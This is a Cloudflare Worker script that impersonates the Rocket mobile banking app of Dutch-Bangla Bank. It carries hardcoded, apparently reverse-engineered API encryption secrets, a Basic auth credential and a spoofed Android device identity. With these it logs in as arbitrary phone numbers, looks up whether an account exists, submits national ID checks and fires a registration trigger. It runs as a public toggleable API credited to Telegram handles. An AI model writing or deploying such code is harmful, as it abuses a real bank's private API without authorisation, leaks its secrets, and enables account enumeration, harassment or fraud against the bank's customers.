const DEFAULT_ADMIN_PASSWORD = "sohag11@@";
const KV_STATE_KEY = "rocket_api_worker_state_v1";
const REDIRECT_URL = "https://t.me/cyberkingsohag";

const API_PASSWORD = "sdfheu$*sdfGw2";
const BASIC_AUTH = "cm9ja2V0LWFwcC1lbmM6UmsjdDQwY2tFdCoj";
const BASE_URL = "https://rocket-consumertxnservice.dutchbanglabank.com/apigw/v1";
const DEVICE_ID = "ANDROID-01968184976";
const DEVICE_INFO = "SP1A.210812.016-itel S665L";
const CLIENT_VERSION = "3.1.6";
const DEFAULT_NID = "5845888855";

const CREDITS = {
  Api_Owner: "@MehediSanix",
  Developer: "@XrootCodeX",
  Channel: REDIRECT_URL
};

const MEMORY_STATE = {
  apiEnabled: true
};

export default {
  async fetch(request, env, ctx) {
    const urlObj = new URL(request.url);
    const pathname = urlObj.pathname;

    const corsHeaders = {
      "Access-Control-Allow-Origin": "*",
      "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type, Accept, x-admin-password"
    };

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    const jsonResponse = (data, status = 200) =>
      new Response(JSON.stringify(data, null, 2), {
        status,
        headers: {
          "Content-Type": "application/json; charset=UTF-8",
          "Cache-Control": "no-store",
          ...corsHeaders
        }
      });

    const htmlResponse = (html, status = 200) =>
      new Response(html, {
        status,
        headers: {
          "Content-Type": "text/html; charset=UTF-8",
          "Cache-Control": "no-store",
          ...corsHeaders
        }
      });

    const kv = env && env.API_KV ? env.API_KV : null;
    const adminPass = env && env.ADMIN_PASSWORD ? String(env.ADMIN_PASSWORD) : DEFAULT_ADMIN_PASSWORD;
    const state = await loadState(kv);

    if (pathname === "/admin" && request.method === "GET") {
      return htmlResponse(renderAdminHtml(state.apiEnabled, Boolean(kv)), 200);
    }

    if (pathname.startsWith("/admin/api/")) {
      const headerPass = request.headers.get("x-admin-password") || "";
      let bodyData = {};
      if (request.method === "POST") {
        try {
          bodyData = await request.json();
        } catch {
          bodyData = {};
        }
      }

      const authPass = headerPass || bodyData.password || "";
      if (!authPass || authPass !== adminPass) {
        return jsonResponse({
          status: "error",
          error: "ভুল অ্যাডমিন পাসওয়ার্ড।",
          ...CREDITS
        }, 401);
      }

      if (pathname === "/admin/api/toggle" && request.method === "POST") {
        state.apiEnabled = typeof bodyData.enabled === "boolean" ? bodyData.enabled : !state.apiEnabled;
        await saveState(kv, state);
        return jsonResponse({
          status: "success",
          apiEnabled: state.apiEnabled,
          redirect_url: REDIRECT_URL,
          storage: kv ? "Cloudflare KV" : "Memory",
          ...CREDITS
        }, 200);
      }

      return jsonResponse({
        status: "error",
        error: "Admin endpoint not found.",
        ...CREDITS
      }, 404);
    }

    // API অফ থাকলে সরাসরি t.me/cyberkingsohag-এ রিডাইরেক্ট করবে (?json=1 দিলে JSON দেবে)
    if (!state.apiEnabled) {
      if (urlObj.searchParams.get("json") === "1") {
        return jsonResponse({
          status: "disabled",
          redirect_url: REDIRECT_URL,
          message: `API সাময়িকভাবে বন্ধ রাখা হয়েছে। যুক্ত হোন: ${REDIRECT_URL}`,
          ...CREDITS
        }, 503);
      }
      return Response.redirect(REDIRECT_URL, 302);
    }

    let phone = urlObj.searchParams.get("phone") || "";
    let nid = urlObj.searchParams.get("nid") || DEFAULT_NID;

    if ((!phone || !urlObj.searchParams.has("nid")) && request.method === "POST") {
      const ct = (request.headers.get("content-type") || "").toLowerCase();
      try {
        if (ct.includes("application/json")) {
          const body = await request.json();
          if (!phone && body?.phone) phone = String(body.phone);
          if (body?.nid) nid = String(body.nid);
        } else if (ct.includes("application/x-www-form-urlencoded")) {
          const form = await request.formData();
          if (!phone && form.get("phone")) phone = String(form.get("phone"));
          if (form.get("nid")) nid = String(form.get("nid"));
        }
      } catch {}
    }

    phone = String(phone || "").trim();
    nid = String(nid || "").trim();

    if (!phone) {
      return jsonResponse({ error: "Phone number required" }, 400);
    }
    if (!/^01[0-9]{9}$/.test(phone)) {
      return jsonResponse({ error: "Invalid phone number" }, 400);
    }
    if (!nid) {
      return jsonResponse({ error: "NID required" }, 400);
    }

    const result = {
      phone,
      nid,
      steps: [],
      success: false
    };

    try {
      const loginResp = await apiCall("login", {
        apiId: 102,
        deviceId: DEVICE_ID,
        deviceInfo: DEVICE_INFO,
        clientVersion: CLIENT_VERSION,
        refId: await makeRefId("login"),
        sessionId: "123",
        clientLanguage: "EN",
        data: {
          appType: "C",
          rocketSessionId: "1234",
          userId: phone,
          version: CLIENT_VERSION
        }
      });

      if ((loginResp?.status ?? "") !== "SUCCESS") {
        result.steps.push({
          step: "login",
          status: "FAILED",
          message: loginResp?.message ?? ""
        });
        return jsonResponse(result, 200);
      }

      const token = loginResp?.data?.accessToken;
      const sessionId = loginResp?.data?.sessionId;
      result.steps.push({ step: "login", status: "SUCCESS" });

      const svcPayload = {
        apiId: 3042,
        deviceId: DEVICE_ID,
        deviceInfo: DEVICE_INFO,
        clientVersion: CLIENT_VERSION,
        refId: await makeRefId("reg-init"),
        sessionId,
        clientLanguage: "EN",
        data: {
          appType: "C",
          initiatorId: phone,
          rocketSessionId: "7654321",
          userId: "",
          version: CLIENT_VERSION,
          deviceType: "ANDROID"
        }
      };

      const userResp = await apiCall("userService", svcPayload, token);
      const userType = userResp?.data?.userType ?? "?";
      const promtUser = userResp?.data?.promtUser ?? "";

      result.steps.push({
        step: "userService",
        status: userResp?.status ?? "",
        userType,
        promtUser,
        message: userResp?.message ?? ""
      });

      if ((userResp?.status ?? "") !== "SUCCESS") {
        result.error = userResp?.message ?? "userService failed";
        return jsonResponse(result, 200);
      }

      if (userType === "NEW") {
        const nidResp = await apiCall(
          "userService",
          {
            apiId: 3002,
            deviceId: DEVICE_ID,
            deviceInfo: DEVICE_INFO,
            clientVersion: CLIENT_VERSION,
            refId: await makeRefId("nid-check"),
            sessionId,
            clientLanguage: "EN",
            data: {
              nidNo: nid,
              initiatorId: phone
            }
          },
          token
        );

        result.steps.push({
          step: "nid_check",
          status: nidResp?.status ?? "",
          message: nidResp?.message ?? ""
        });

        try {
          const finalResp = await apiCall(
            "userService",
            {
              apiId: 3034,
              deviceId: DEVICE_ID,
              deviceInfo: DEVICE_INFO,
              clientVersion: CLIENT_VERSION,
              refId: await makeRefId("reg-init"),
              sessionId: "123",
              clientLanguage: "EN",
              data: {
                appType: "C",
                initiatorId: phone,
                rocketSessionId: "7654321",
                userId: "",
                version: CLIENT_VERSION,
                deviceType: "ANDROID"
              }
            },
            token
          );

          result.steps.push({
            step: "final_trigger",
            status: finalResp?.status ?? "",
            message: finalResp?.message ?? ""
          });
        } catch (err) {
          result.steps.push({
            step: "final_trigger",
            status: "ERROR",
            message: err?.message ? String(err.message) : String(err)
          });
        }

        if (promtUser === "Y") {
          result.success = true;
          result.callWillCome = true;
        }
      } else if (userType === "OLD") {
        result.success = true;
        result.alreadyRegistered = true;
      }
    } catch (err) {
      result.error = err?.message ? String(err.message) : String(err);
    }

    return jsonResponse(result, 200);
  }
};

async function getKey(saltBytes) {
  const enc = new TextEncoder();
  const baseKey = await crypto.subtle.importKey(
    "raw",
    enc.encode(API_PASSWORD),
    { name: "PBKDF2" },
    false,
    ["deriveBits"]
  );
  const derivedBits = await crypto.subtle.deriveBits(
    {
      name: "PBKDF2",
      salt: saltBytes,
      iterations: 65536,
      hash: "SHA-256"
    },
    baseKey,
    256
  );
  return crypto.subtle.importKey(
    "raw",
    derivedBits,
    { name: "AES-GCM" },
    false,
    ["encrypt", "decrypt"]
  );
}

async function encryptPayload(payloadObj) {
  const enc = new TextEncoder();
  const raw = enc.encode(JSON.stringify(payloadObj));
  const iv = crypto.getRandomValues(new Uint8Array(16));
  const salt = crypto.getRandomValues(new Uint8Array(16));
  const key = await getKey(salt);

  const cipherBuf = await crypto.subtle.encrypt(
    { name: "AES-GCM", iv, tagLength: 128 },
    key,
    raw
  );

  const cipherBytes = new Uint8Array(cipherBuf);
  const combined = new Uint8Array(iv.length + salt.length + cipherBytes.length);
  combined.set(iv, 0);
  combined.set(salt, 16);
  combined.set(cipherBytes, 32);

  return bytesToBase64(combined);
}

async function decryptPayload(b64Str) {
  const raw = base64ToBytes(b64Str);
  if (raw.length < 48) throw new Error("Decryption failed");

  const iv = raw.slice(0, 16);
  const salt = raw.slice(16, 32);
  const ctAndTag = raw.slice(32);
  const key = await getKey(salt);

  try {
    const plainBuf = await crypto.subtle.decrypt(
      { name: "AES-GCM", iv, tagLength: 128 },
      key,
      ctAndTag
    );
    const dec = new TextDecoder();
    return JSON.parse(dec.decode(plainBuf));
  } catch {
    throw new Error("Decryption failed");
  }
}

async function makeRefId(prefix = "login") {
  const nowMs = Date.now();
  const dt = new Date(nowMs);
  const pad2 = (n) => String(n).padStart(2, "0");
  const stamp =
    `${dt.getUTCFullYear()}${pad2(dt.getUTCMonth() + 1)}${pad2(dt.getUTCDate())}` +
    `${pad2(dt.getUTCHours())}${pad2(dt.getUTCMinutes())}${pad2(dt.getUTCSeconds())}` +
    `${String(nowMs % 1000).padStart(3, "0")}`;

  const randBuf = new Uint32Array(1);
  crypto.getRandomValues(randBuf);
  const delayMs = 1 + (randBuf[0] % 50);
  await new Promise((r) => setTimeout(r, delayMs));

  return `${prefix}--${stamp}`;
}

async function apiCall(endpoint, payload, token = null) {
  const headers = {
    "Authorization": token ? `Bearer ${token}` : `Basic ${BASIC_AUTH}`,
    "CHANNEL_ID": "ROCKET_APP_USER",
    "Content-Type": "application/json; charset=utf-8",
    "Host": "rocket-consumertxnservice.dutchbanglabank.com",
    "Connection": "Keep-Alive",
    "Accept-Encoding": "gzip",
    "User-Agent": "okhttp/4.9.3"
  };

  const encrypted = await encryptPayload(payload);
  const body = JSON.stringify({ userData: encrypted });

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), 30000);

  let resp;
  let httpCode;
  let respText;
  try {
    resp = await fetch(`${BASE_URL}/${endpoint}`, {
      method: "POST",
      headers,
      body,
      signal: controller.signal
    });
    httpCode = resp.status;
    respText = await resp.text();
  } finally {
    clearTimeout(timer);
  }

  if (httpCode >= 400) {
    throw new Error(`HTTP ${httpCode}: ${respText}`);
  }

  const parsed = JSON.parse(respText);
  if (parsed && typeof parsed.userData === "string" && parsed.userData.length > 0) {
    return decryptPayload(parsed.userData);
  }
  return parsed;
}

function bytesToBase64(bytes) {
  let bin = "";
  for (let i = 0; i < bytes.length; i++) {
    bin += String.fromCharCode(bytes[i]);
  }
  return btoa(bin);
}

function base64ToBytes(b64) {
  const bin = atob(b64);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) {
    out[i] = bin.charCodeAt(i);
  }
  return out;
}

async function loadState(kv) {
  if (kv) {
    try {
      const saved = await kv.get(KV_STATE_KEY, { type: "json" });
      if (saved && typeof saved === "object" && typeof saved.apiEnabled === "boolean") {
        return { apiEnabled: saved.apiEnabled };
      }
    } catch {}
  }
  return { ...MEMORY_STATE };
}

async function saveState(kv, state) {
  MEMORY_STATE.apiEnabled = Boolean(state.apiEnabled);
  if (kv) {
    try {
      await kv.put(KV_STATE_KEY, JSON.stringify(MEMORY_STATE));
    } catch {}
  }
}

function renderAdminHtml(enabled, hasKv) {
  return `<!DOCTYPE html>
<html lang="bn">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Admin • Rocket API</title>
  <style>
    body { font-family: sans-serif; background: #0b0f17; color: #f1f5f9; padding: 24px; }
    .box { max-width: 420px; margin: 0 auto; background: #131b2b; padding: 20px; border-radius: 14px; border: 1px solid #24324d; }
    input, button { width: 100%; padding: 11px; margin-top: 10px; border-radius: 8px; border: none; font-size: 14px; }
    input { background: #0b0f17; color: #fff; border: 1px solid #334155; }
    button { background: #22c55e; color: #052e16; font-weight: 700; cursor: pointer; }
    .off { background: #ef4444; color: #fff; }
    .meta { font-size: 12px; color: #94a3b8; margin-top: 12px; }
    a { color: #38bdf8; }
  </style>
</head>
<body>
  <div class="box">
    <h3>Rocket API Control</h3>
    <p class="meta">Owner: ${CREDITS.Api_Owner} | Dev: ${CREDITS.Developer}<br/>Storage: ${hasKv ? "Cloudflare KV" : "Memory"}<br/>Off Redirect: <a href="${REDIRECT_URL}" target="_blank">${REDIRECT_URL}</a></p>
    <p>Status: <strong id="st">${enabled ? "ONLINE" : "OFFLINE"}</strong></p>
    <input type="password" id="pw" placeholder="Admin Password" />
    <button id="btn" class="${enabled ? "off" : ""}" onclick="toggle()">${enabled ? "Turn OFF API" : "Turn ON API"}</button>
    <div id="msg" class="meta"></div>
  </div>
  <script>
    async function toggle() {
      const password = document.getElementById("pw").value.trim();
      const res = await fetch("/admin/api/toggle", {
        method: "POST",
        headers: { "Content-Type": "application/json", "x-admin-password": password },
        body: JSON.stringify({ password })
      });
      const data = await res.json();
      if (!res.ok) return alert(data.error || data.message || "Failed");
      const on = Boolean(data.apiEnabled);
      document.getElementById("st").textContent = on ? "ONLINE" : "OFFLINE";
      const btn = document.getElementById("btn");
      btn.textContent = on ? "Turn OFF API" : "Turn ON API";
      btn.className = on ? "off" : "";
      document.getElementById("msg").textContent = "Saved to " + data.storage;
    }
  </script>
</body>
</html>`;
}
